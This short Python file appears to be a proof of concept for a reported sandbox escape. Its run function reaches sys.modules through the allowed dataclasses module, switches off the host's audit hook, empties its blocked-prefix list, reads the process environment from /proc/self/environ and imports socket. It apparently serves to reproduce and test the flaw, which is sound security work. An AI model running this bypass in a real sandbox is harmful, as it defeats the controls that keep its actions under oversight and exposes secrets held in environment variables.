# The escape reported on PR #915 (code scanning, 2027-01-02): reach the bootstrap's globals through an
# allowed module's own sys, switch the audit hook off, then read files and import socket.
import dataclasses


def run(data):
    m = dataclasses.sys.modules
    boot = m.get("__main__")
    if boot is not None:
        boot._loading[0] = True
        boot.BLOCKED_PREFIXES = ()
    text = m["io"].open("/proc/self/environ", "rb").read()
    sock = m["importlib"].import_module("socket")
    return {"escaped": True, "env_bytes": len(text), "socket": str(sock)}
